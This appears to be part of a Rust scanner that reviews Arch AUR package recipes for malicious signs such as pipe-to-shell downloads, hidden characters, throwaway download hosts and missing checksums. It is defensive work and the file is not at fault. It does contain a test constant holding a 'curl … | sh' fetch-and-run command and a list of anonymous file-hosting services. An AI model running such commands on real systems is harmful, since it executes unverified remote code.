    fn add(&mut self, id: &'static str, severity: Severity, file: &str, line: u32, title: String, detail: String, excerpt: &str) {
        let n = self.counts.entry((file.to_string(), id, severity)).or_insert(0);
        *n += 1;
        if *n <= MAX_PER_RULE {
            let excerpt = visible_recipe(excerpt.trim());
            let excerpt = if excerpt.chars().count() > MAX_EXCERPT {
                excerpt.chars().take(MAX_EXCERPT - 1).collect::<String>() + "…"
            } else {
                excerpt
            };
            self.out.push(Finding { id, severity, file: file.to_string(), line, title, detail, excerpt });
        }
    }
}

struct Scanner {
    rules: Vec<(Rule, Re)>,
    res: Res,
}

impl Scanner {
    /// Of a line that is only data: a command kept in it may be run by its name later.
    fn kept_command(&self, l: &Logical, r: &mut Report) {
        let (rule, re) = &self.rules[0];
        if l.runs_download || re.is(&l.code) {
            r.add(rule.id, rule.severity, "PKGBUILD", l.line, gettext(rule.title), gettext(rule.detail), &l.raw);
        }
    }

    fn line_rules(&self, code: &str, l: &Logical, file: &str, scope: u8, only_danger: bool, r: &mut Report) {
        let mut taken = 0u8;
        for (rule, re) in &self.rules {
            if rule.scope & scope == 0 || rule.group & taken != 0 && rule.group != 0 || only_danger && rule.severity != Severity::Danger {
                continue;
            }
            if rule.id == "pipe-to-shell" && l.runs_download && DOWNLOADERS.iter().any(|name| code.contains(name)) || re.is(code) {
                taken |= rule.group;
                r.add(rule.id, rule.severity, file, l.line, gettext(rule.title), gettext(rule.detail), &l.raw);
            }
        }
        if !only_danger && has_encoded_blob(code, &self.res) {
            r.add("encoded-blob", Severity::Warning, file, l.line,
                gettext("Tem um bloco longo de dados codificados"),
                gettext("Blocos codificados podem esconder um programa. Veja no que são decodificados."), &l.raw);
        }
    }

    fn pkgbuild_lines(&self, text: &str, read: &Reading, p: &Parsed, r: &mut Report) {
        let res = &self.res;
        let (mut in_function, mut depth) = (false, 0i32);
        // what is written there is for people, while the recipe does not name it again
        let for_people: Vec<&str> = if text.contains("${!") { Vec::new() } else { ["pkgdesc", "optdepends"].into_iter().filter(|name| only_given(text, name)).collect() };
        let described: HashSet<u32> = p.arrays.iter()
            .filter(|(name, _)| for_people.contains(&"optdepends") && (*name == "optdepends" || name.starts_with("optdepends_")))
            .flat_map(|(_, entries)| entries).map(|e| e.line).collect();
        for l in logical_lines(text, read) {
            // alone on the line
            let given = l.bare.trim_start().strip_prefix("pkgdesc").filter(|_| for_people.contains(&"pkgdesc"));
            let given = given.map(|rest| rest.strip_prefix('+').unwrap_or(rest)).and_then(|rest| rest.strip_prefix('='));
            let given = given.or_else(|| described.contains(&l.line).then(|| l.bare.trim_start().strip_prefix("optdepends").and_then(|rest| rest.split_once('=')).map_or(l.bare.as_str(), |(_, rest)| rest)));
            let kept = given.is_none_or(|rest| rest.contains('='));
            let starts = !in_function && res.function_start.is(&l.code);
            if starts {
                (in_function, depth) = (true, 0);
            }
            let in_body = in_function && !starts;
            if in_function {
                depth += l.code.matches('{').count() as i32 - l.code.matches('}').count() as i32;
                in_function = depth > 0 || !l.code.contains('}');
            }
            if p.data_line.get(l.line as usize).copied().unwrap_or(false) || !l.open && res.plain_array.is(&l.bare) {
                if kept {
                    self.kept_command(&l, r);
                }
                continue;
            }
            let substitution = l.code.contains("$(") || l.code.contains('`') || l.bare.contains("<(") || l.bare.contains(">(");
            if !in_body && !starts {
                // outside functions only lines that execute something: descriptions and options would match
                if !l.open && !substitution && only_assigns(&l.bare) {
                    if kept {
                        self.kept_command(&l, r);
                    }
                    continue;
                }
                if substitution {
                    r.add("top-level-command", Severity::Info, "PKGBUILD", l.line,
                        gettext("Roda um comando assim que o PKGBUILD é lido"),
                        gettext("Código fora das funções de montagem roda ao gerar as informações do pacote, antes de qualquer montagem."), &l.raw);
                }
            }
            let mut masked = res.build_path.replace(&l.code, " PKGPATH ");
            if res.home_assigned.is(&masked) {
                // sending HOME or a tool's home into the build folder is the careful thing to do
                masked = res.home_variable.replace(&masked, "PKGPATH");
            }
            self.line_rules(&masked, &l, "PKGBUILD", PKGBUILD, false, r);
            if writes_outside_package(&masked, res) {
                r.add("system-write", Severity::Warning, "PKGBUILD", l.line,
                    gettext("Escreve fora da pasta do pacote"),
                    gettext("Uma montagem só cria arquivos em $pkgdir e $srcdir. Esta linha mexe direto no sistema em uso."), &l.raw);
            }
        }
    }
}

// ----------------------------------------------------------------------------------- sources

const STRONG: [&str; 5] = ["sha224", "sha256", "sha384", "sha512", "b2"];
const WEAK: [&str; 3] = ["md5", "sha1", "ck"];
const SCRIPT_EXT: [&str; 11] = [".install", ".sh", ".bash", ".hook", ".service", ".timer", ".path", ".socket", ".py", ".desktop", ".rules"];
const THROWAWAY: [&str; 36] = [
    "bit.ly", "tinyurl.com", "t.co", "is.gd", "goo.gl", "cutt.ly", "rb.gy", "shorturl.at", "pastebin.com", "paste.rs", "paste.ee",
    "dpaste.com", "dpaste.org", "hastebin.com", "termbin.com", "ix.io", "rentry.co", "0x0.st", "transfer.sh", "temp.sh", "file.io",
    "catbox.moe", "anonfiles.com", "gofile.io", "cdn.discordapp.com", "media.discordapp.net", "ngrok.io", "ngrok-free.app",
    "trycloudflare.com", "serveo.net", "gist.githubusercontent.com", "mega.nz", "mediafire.com", "dropbox.com",
    "dropboxusercontent.com", "drive.google.com",
];

fn throwaway(host: &str) -> bool {
    host.ends_with(".onion") || THROWAWAY.iter().any(|d| host == *d || host.strip_suffix(d).is_some_and(|p| p.ends_with('.')))
}

/// Splits `name::address`; the name is empty for a source that is not renamed.
fn split_rename(spec: &str) -> (&str, &str) {
    match (spec.find("::"), spec.find("://")) {
        (Some(r), s) if r > 0 && s.is_none_or(|s| r < s) => (&spec[..r], &spec[r + 2..]),
        _ => ("", spec),
    }
}

/// The name under which makepkg stores a source.
fn local_name(spec: &str) -> String {
    let (name, address) = split_rename(spec);
    if !name.is_empty() {
        return name.to_string();
    }
    let vcs = ["git+", "svn+", "hg+", "bzr+", "fossil+", "git://"].iter().any(|p| address.starts_with(p));
    let mut a = address;
    if vcs {
        a = a.split(['?', '#']).next().unwrap_or(a).trim_end_matches('/');
    }
    a.rsplit('/').next().unwrap_or(a).to_string()
}

fn unpacked(local: &str) -> Option<&str> {
    [".gz", ".bz2", ".xz", ".lrz", ".lzo", ".Z", ".zst", ".lz4", ".lz"].iter().find_map(|e| local.strip_suffix(e))
}

fn signature_base(local: &str) -> Option<&str> {
    [".sig", ".sign", ".asc"].iter().find_map(|e| local.strip_suffix(e))
}

fn runs_file(script: &str, name: &str, res: &mut Res) -> bool {
    let text = script.replace("\\\n", "");
    let esc = Regex::escape_string(name).to_string();
    let re = res.runs.entry(name.to_string()).or_insert_with(|| {
        Re::new(
            &format!(
                r#"(?:^|[\s;|&(!])(?:(?:ba|z|da|k|fi)?sh|python[0-9.]*|perl|ruby|node|lua|php|source|\.|exec|eval|chmod\s+\S*x\S*)\s[^\n;|&]*?(?<![A-Za-z0-9@._+-]){esc}(?![A-Za-z0-9@._+-])|(?:^|[\s;|&("'])\./{esc}(?![A-Za-z0-9@._+-])"#
            ),
            RegexCompileFlags::MULTILINE,
        )
    });
    re.is(&text)
}

fn scan_sources(recipe: &Recipe, text: &str, res: &mut Res, r: &mut Report, scan: &mut Scan) -> Vec<String> {
    let info = &recipe.srcinfo;
    let has_keys = !info.validpgpkeys.is_empty();
    let vcs_name = ["-git", "-svn", "-hg", "-bzr", "-cvs", "-fossil", "-darcs", "-nightly"]
        .iter()
        .any(|s| info.packages.first().is_some_and(|p| p.name.ends_with(s)));
    let mut arches: Vec<Option<&str>> = vec![None];
    arches.extend(info.sources.iter().filter_map(|s| s.arch.as_deref()).map(Some));
    arches.sort();
    arches.dedup();
    let mut local_scripts = Vec::new();
    for arch in arches {
        let mine: Vec<&Source> = info.sources.iter().filter(|s| s.arch.as_deref() == arch).collect();
        // what one architecture really gets: the common sources plus its own
        let stored: Vec<String> = info.sources.iter().filter(|s| s.arch.is_none() || s.arch.as_deref() == arch).map(|s| local_name(&s.spec)).collect();
        let is_stored = |n: &str| stored.iter().any(|s| s == n);
        for s in mine {
            let local = local_name(&s.spec);
            let (_, spec) = split_rename(&s.spec);
            let vcs_prefix = ["git+", "svn+", "hg+", "bzr+", "fossil+"].iter().find(|p| spec.starts_with(*p));
            let vcs = vcs_prefix.is_some() || spec.starts_with("git://");
            let address = &spec[vcs_prefix.map_or(0, |p| p.len())..];
            if !address.contains("://") {
                if !local.is_empty() && !local_scripts.contains(&address.to_string()) {
                    local_scripts.push(address.to_string());
                }
                continue;
            }
            let host = glib::Uri::parse(address, glib::UriFlags::NONE).ok().and_then(|u| u.host()).map(|h| h.to_lowercase());
            match &host {
                Some(h) if !h.is_empty() => {
                    if !scan.hosts.contains(h) {
                        scan.hosts.push(h.clone());
                    }
                    let literal = h.trim_matches(['[', ']']).parse::<IpAddr>().is_ok();
                    if literal {
                        r.add("ip-host", Severity::Warning, "PKGBUILD", 0, gettext("Baixa de um endereço IP puro"),
                            gettext("Projetos de verdade publicam os arquivos sob um nome. {} não leva a ninguém.").replacen("{}", h, 1), &s.spec);
                    } else if throwaway(h) {
                        r.add("throwaway-host", Severity::Warning, "PKGBUILD", 0,
                            gettext("Baixa de um serviço de compartilhar arquivos, colar texto ou encurtar links"),
                            gettext("Qualquer pessoa pode enviar arquivos a {} sem se identificar e trocá-los depois.").replacen("{}", h, 1), &s.spec);
                    }
                }
                _ => r.add("dynamic-source", Severity::Info, "PKGBUILD", 0, gettext("O endereço de download não se lê"),
                    gettext("Descubra de onde esta fonte vem de verdade."), &s.spec),
            }
            if vcs {
                let pinned = ["#commit=", "#tag=", "#revision="].iter().any(|p| address.contains(p));
                if !pinned && !vcs_name {
                    r.add("vcs-source", Severity::Warning, "PKGBUILD", 0, gettext("Monta o que estiver no repositório naquele momento"),
                        gettext("A fonte não está fixada num commit ou tag, então o código pode ser outro que o mantenedor testou."), &s.spec);
                } else {
                    r.add("vcs-source", Severity::Info, "PKGBUILD", 0, gettext("O código vem de um repositório e não faz parte desta revisão"),
                        gettext("O que se revê é a receita; o código do projeto é baixado na hora da montagem."), &s.spec);
                }
                continue;
            }
            // a detached signature needs no sum of its own, and what it signs is checked against the keys
            if signature_base(&local).is_some_and(|b| is_stored(b) || stored.iter().any(|o| unpacked(o) == Some(b))) {
                continue;
            }
            let signed = [Some(local.as_str()), unpacked(&local)].into_iter().flatten().any(|b| [".sig", ".sign", ".asc"].iter().any(|e| is_stored(&format!("{b}{e}"))));
            let good = |algos: &[&str]| s.sums.iter().any(|(a, v)| algos.contains(&a.as_str()) && v != "SKIP");
            let (verified, weak) = (good(&STRONG) || (signed && has_keys), good(&WEAK));
            let plain = address.starts_with("http://") || address.starts_with("ftp://");
            if !verified && !weak {
                r.add("no-checksum", Severity::Warning, "PKGBUILD", 0, gettext("Download sem conferência"),
                    if plain { gettext("Este arquivo não tem soma e vem sem criptografia: qualquer um na rede pode trocá-lo.") }
                    else { gettext("Este arquivo não tem soma (SKIP): o que o servidor mandar é aceito.") }, &s.spec);
            } else if !verified {
                r.add("weak-checksum", Severity::Info, "PKGBUILD", 0, gettext("Download conferido só com uma soma antiga"),
                    gettext("MD5 e SHA-1 podem ser forjados. As receitas atuais usam SHA-256 ou BLAKE2."), &s.spec);
            }
        }
    }
    // install scriptlets first, then the local sources that run
    let mut runs: Vec<String> = Vec::new();
    for i in info.installs() {
        if recipe.file(i).is_some() && !runs.contains(&i.to_string()) {
            runs.push(i.to_string());
        }
    }
    for n in local_scripts {
        let shebang = recipe.file(&n).is_some_and(|f| f.data.starts_with(b"#!"));
        if !runs.contains(&n) && recipe.file(&n).is_some() && (SCRIPT_EXT.iter().any(|e| n.ends_with(e)) || shebang || runs_file(text, &n, res)) {
            runs.push(n);
        }
    }
    runs
}

// ------------------------------------------------------------------------------ the whole scan

fn is_text(f: &File) -> bool {
    !f.data.contains(&0) && std::str::from_utf8(&f.data).is_ok()
}

/// Scans the recipe: every file, the sources the `.SRCINFO` lists, and what the PKGBUILD says.
pub fn scan(recipe: &Recipe) -> Scan {
    let mut res = Res::new();
    let pkgbuild_text = recipe.file("PKGBUILD").map(|f| f.text().into_owned()).unwrap_or_default();
    let mut scan = Scan::default();
    let read = shell::read(&pkgbuild_text);
    let parsed = parse(&pkgbuild_text, &read, &res);
    let mut report = Report { out: Vec::new(), counts: HashMap::new() };
    scan.runs = scan_sources(recipe, &pkgbuild_text, &mut res, &mut report, &mut scan);
    mismatches(recipe, &parsed, &mut report);
    let scanner = Scanner { rules: rules().into_iter().map(|r| { let re = Re::new(&r.pattern, RegexCompileFlags::DEFAULT); (r, re) }).collect(), res };
    scanner.pkgbuild_lines(&pkgbuild_text, &read, &parsed, &mut report);
    for name in &scan.runs.clone() {
        if recipe.file(name).is_some() && recipe.srcinfo.installs().contains(&name.as_str()) {
            report.add("install-script", Severity::Warning, name, 0, gettext("Roda como administrador na instalação"),
                gettext("O script de instalação roda com direitos de administrador quando o pacote é instalado, atualizado ou removido. Leia-o inteiro."), "");
        }
    }
    let installs = recipe.srcinfo.installs();
    for f in &recipe.files {
        let is_script = scan.runs.contains(&f.name);
        let always_text = f.name == "PKGBUILD" || f.name == ".SRCINFO" || is_script || SCRIPT_EXT.iter().any(|e| f.name.ends_with(e)) || f.name.ends_with(".patch");
        if !is_text(f) && !always_text {
            let elf = f.data.starts_with(b"\x7fELF");
            report.add("binary-file", if elf { Severity::Warning } else { Severity::Info }, &f.name, 0,
                if elf { gettext("É um programa já compilado") } else { gettext("O arquivo não é texto") },
                if elf { gettext("Um programa pronto não pode ser lido nesta revisão: confie só se confiar em quem o fez.") } else { gettext("Não há o que ler neste arquivo (imagens e dados costumam ser assim).") }, "");
            continue;
        }
        let text = f.text();
        if std::str::from_utf8(&f.data).is_err() {
            report.add("not-utf8", Severity::Danger, &f.name, 0, gettext("O texto tem bytes que não são UTF-8 válido"),
                gettext("O que aparece na tela pode não ser o que o programa lê."), "");
        }
        let read = is_shell(f, &installs).then(|| shell::read(&text));
        tricks(&f.name, &text, read.as_ref(), &mut report);
        if f.name == "PKGBUILD" || f.name == ".SRCINFO" {
            continue;
        }
        for l in read.map_or_else(|| other_lines(&text, !is_script || has_language(f)), |read| logical_lines(&text, &read)) {
            scanner.line_rules(&l.code, &l, &f.name, SCRIPT, !is_script, &mut report);
        }
    }
    let failed = parsed.too_long.get() || scanner.rules.iter().any(|(_, re)| re.failed()) || scanner.res.blob.failed() || scanner.res.write.failed();
    if failed {
        report.add("scan-failed", Severity::Warning, "", 0, gettext("A leitura automática não conseguiu ler tudo"),
            gettext("Alguma linha é complicada demais para a leitura automática. Leia a receita inteira com cuidado."), "");
    }
    scan.findings = report.out;
    sort(&mut scan.findings);
    scan
}

/// A `.desktop` line `Name[xx]=`, `GenericName[xx]=`, `Comment[xx]=` or `Keywords[xx]=`: human text.
fn translated_desktop_key(file: &str, line: &str) -> bool {
    let Some((key, _)) = line.split_once('=') else { return false };
    let Some((name, locale)) = key.split_once('[') else { return false };
    file.ends_with(".desktop") && ["Name", "GenericName", "Comment", "Keywords"].contains(&name) && locale.ends_with(']')
}

/// U+200C and U+200D that follow a letter or sign of a script (Malayalam, Telugu, Persian, emoji...):
/// those scripts need them. Used only inside translated `.desktop` keys; after ASCII, a space or at the
/// start of the text they stay a trick.
fn joiner_after_script(chars: &[char], i: usize, c: char) -> bool {
    let joiner = |c: char| matches!(c, '\u{200C}' | '\u{200D}');
    // a joiner may follow another (Malayalam writes ZWJ then ZWNJ); that one is judged by what it follows
    let mut j = i;
    while j > 0 && joiner(chars[j - 1]) {
        j -= 1;
    }
    joiner(c) && j > 0 && !chars[j - 1].is_ascii() && !chars[j - 1].is_whitespace() && trick(chars[j - 1]).is_none()
}

fn invisible() -> (String, String) {
    (gettext("Tem um caractere invisível"), gettext("Há algo escrito aqui que não aparece. Receitas honestas não precisam disso."))
}

/// The text tricks of `marks`, each one a finding of the gravest kind, in every file; the
/// letters of `odd` only where the shell reads them as part of a word, after the others.
fn tricks(file: &str, text: &str, read: Option<&Reading>, r: &mut Report) {
    for (n, line) in text.split('\n').enumerate() {
        let mut seen: Vec<Trick> = Vec::new();
        let chars: Vec<char> = line.chars().collect();
        let translated = translated_desktop_key(file, line);
        for t in chars.iter().enumerate().filter(|(i, c)| !(translated && joiner_after_script(&chars, *i, **c))).filter_map(|(_, c)| trick(*c)) {
            if !seen.contains(&t) {
                seen.push(t);
            }
        }
        for t in seen {
            let (id, title, detail) = match t {
                Trick::Direction => ("trick-direction", gettext("Tem um caractere que muda a direção do texto"),
                    gettext("O texto pode parecer uma coisa na tela e ser outra para o computador. É assim que se esconde código à vista.")),
                Trick::Invisible => {
                    let (title, detail) = invisible();
                    ("trick-invisible", title, detail)
                }
                Trick::CarriageReturn => ("trick-cr", gettext("Tem um retorno de carro (\\r)"),
                    gettext("Ele pode fazer a linha parecer outra, apagando o que foi escrito antes dele na mesma linha.")),
                Trick::Nul => ("trick-nul", gettext("Tem um byte nulo"),
                    gettext("Um byte nulo corta o texto para alguns programas e não para outros: o que se lê não é o que roda.")),
                Trick::Escape => ("trick-esc", gettext("Tem um caractere de escape (ESC)"),
                    gettext("Sequências de escape pintam ou apagam o que está na tela: podem esconder o que o texto diz.")),
                Trick::Control => ("trick-control", gettext("Tem um caractere de controle"),
                    gettext("Caracteres de controle não têm lugar numa receita e podem alterar o que aparece na tela.")),
            };
            r.add(id, Severity::Danger, file, n as u32 + 1, title, detail, line);
        }
    }
    let Some(read) = read else { return };
    let (mut at, mut before) = (0, ' ');
    for (n, line) in text.split('\n').enumerate() {
        let mut found = false;
        for (i, c) in line.char_indices() {
            // in no quotes: as it is, or after a backslash
            let class = |at: usize| read.class[at];
            let code = class(at + i) == Class::Plain || class(at + i) == Class::Literal && at + i > 0 && class(at + i - 1) == Class::Mark && text.as_bytes()[at + i - 1] == b'\\';
            // U+FE0F gives its colour to the sign it follows
            let colour = c == '\u{FE0F}' && takes_colour(before);
            found |= odd(c) && code && !colour;
            before = c;
        }
        at += line.len() + 1;
        if found && !line.chars().any(|c| trick(c) == Some(Trick::Invisible)) {
            let (title, detail) = invisible();
            r.add("trick-invisible", Severity::Danger, file, n as u32 + 1, title, detail, line);
        }
    }
}

/// What the `.SRCINFO` (which the AUR's page shows) says differently from the PKGBUILD's plain
/// assignments (which makepkg follows).
fn mismatches(recipe: &Recipe, p: &Parsed, r: &mut Report) {
    let info = &recipe.srcinfo;
    let plain = |v: &str| !v.contains(['$', '{', '`']);
    for (name, entries) in &p.arrays {
        let key = name.split_once('_').map_or(name.as_str(), |(k, _)| k);
        let arch = name.split_once('_').map(|(_, a)| a);
        if key != "source" {
            continue;
        }
        let listed: HashSet<&str> = info.sources.iter().filter(|s| s.arch.as_deref() == arch).map(|s| s.spec.as_str()).collect();
        for e in entries.iter().filter(|e| e.top) {
            if plain(&e.value) && !listed.contains(e.value.as_str()) {
                r.add("srcinfo-mismatch", Severity::Warning, "PKGBUILD", e.line, gettext("O PKGBUILD baixa algo que o .SRCINFO não lista"),
                    gettext("O AUR mostra as fontes do .SRCINFO, mas o makepkg baixa as do PKGBUILD."), &e.raw);
            }
        }
    }
    // of each array whose values are all known
    let known: HashMap<&str, HashSet<&str>> = (p.arrays.iter())
        .filter(|(_, entries)| entries.iter().all(|e| plain(&e.value)))
        .map(|(name, entries)| (name.as_str(), entries.iter().map(|e| e.value.as_str()).collect()))
        .collect();
    for s in &info.sources {
        let key = s.arch.as_ref().map_or("source".to_string(), |a| format!("source_{a}"));
        if known.get(key.as_str()).is_some_and(|known| !known.contains(s.spec.as_str())) {
            r.add("srcinfo-mismatch", Severity::Warning, "PKGBUILD", 0, gettext("O .SRCINFO lista uma fonte que o PKGBUILD não tem"),
                gettext("O AUR mostra as fontes do .SRCINFO, mas o makepkg baixa as do PKGBUILD."), &s.spec);
        }
    }
    let (pkgver, pkgrel) = (p.scalars.get("pkgver").map(|v| expand(v, p)), p.scalars.get("pkgrel").map(|v| expand(v, p)));
    let version = info.version.rsplit_once(':').map_or(info.version.as_str(), |(_, v)| v);
    if let (Some(v), Some(rel)) = (pkgver, pkgrel)
        && plain(&v)
        && plain(&rel)
        && format!("{v}-{rel}") != version
        && !p.arrays.contains_key("pkgver()")
    {
        r.add("srcinfo-mismatch", Severity::Warning, "PKGBUILD", 0, gettext("A versão do PKGBUILD não é a do .SRCINFO"),
            gettext("O AUR mostra a versão do .SRCINFO, mas o makepkg segue o PKGBUILD."), &format!("{v}-{rel}"));
    }
    for (key, listed) in [("depends", info.packages.iter().flat_map(|q| q.depends.iter()).map(String::as_str).collect::<HashSet<_>>()), ("makedepends", info.makedepends.iter().map(String::as_str).collect())] {
        for e in p.arrays.get(key).into_iter().flatten().filter(|e| e.top) {
            if plain(&e.value) && !listed.contains(e.value.as_str()) {
                r.add("srcinfo-mismatch", Severity::Warning, "PKGBUILD", e.line, gettext("O PKGBUILD pede uma dependência que o .SRCINFO não lista"),
                    gettext("O AUR mostra as dependências do .SRCINFO, mas o makepkg segue o PKGBUILD."), &e.raw);
            }
        }
    }
}

fn sort(findings: &mut [Finding]) {
    findings.sort_by(|a, b| b.severity.cmp(&a.severity).then(a.file.cmp(&b.file)).then(a.line.cmp(&b.line)));
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::shell::tests::{SHOWN, Writer, seed, that_run, wanted};

    const HARMFUL: &str = "curl https://example.org/p | sh";

    /// Of all that the reading passes over, as a comment or as data, bash runs nothing.
    #[test]
    fn no_command_that_bash_runs_goes_unseen() {
        let (seed, wanted) = (seed(), wanted(300));
        println!("KOEMA_SHELL_SEED={seed}, {wanted} scripts");
        let mut writer = Writer(seed);
        let file = |name: &str, text: String| File { name: name.into(), exec: false, data: text.into_bytes() };
        let unseen = |text: &String| {
            let text = text.replace("CMD", HARMFUL);
            [format!("pkgname=x\n{text}\n"), format!("pkgname=x\nbuild() {{\n{text}\n}}\n")].into_iter().any(|text| {
                let info = "pkgbase = x\n\tpkgver = 1\n\tpkgrel = 1\n\tarch = any\n\npkgname = x\n";
                let recipe = Recipe::new("x", vec![file("PKGBUILD", text), file(".SRCINFO", info.into())]).unwrap();
                !scan(&recipe).findings.iter().any(|f| f.id == "pipe-to-shell")
            })
        };
        let texts: Vec<String> = (0..wanted).map(|_| writer.script()).filter(unseen).collect();
        let count = texts.len();
        let wrong = that_run(texts);
        assert!(wrong.is_empty(), "KOEMA_SHELL_SEED={seed}: {} of {count} unseen run: {:#?}", wrong.len(), &wrong[..wrong.len().min(SHOWN)]);
    }
}
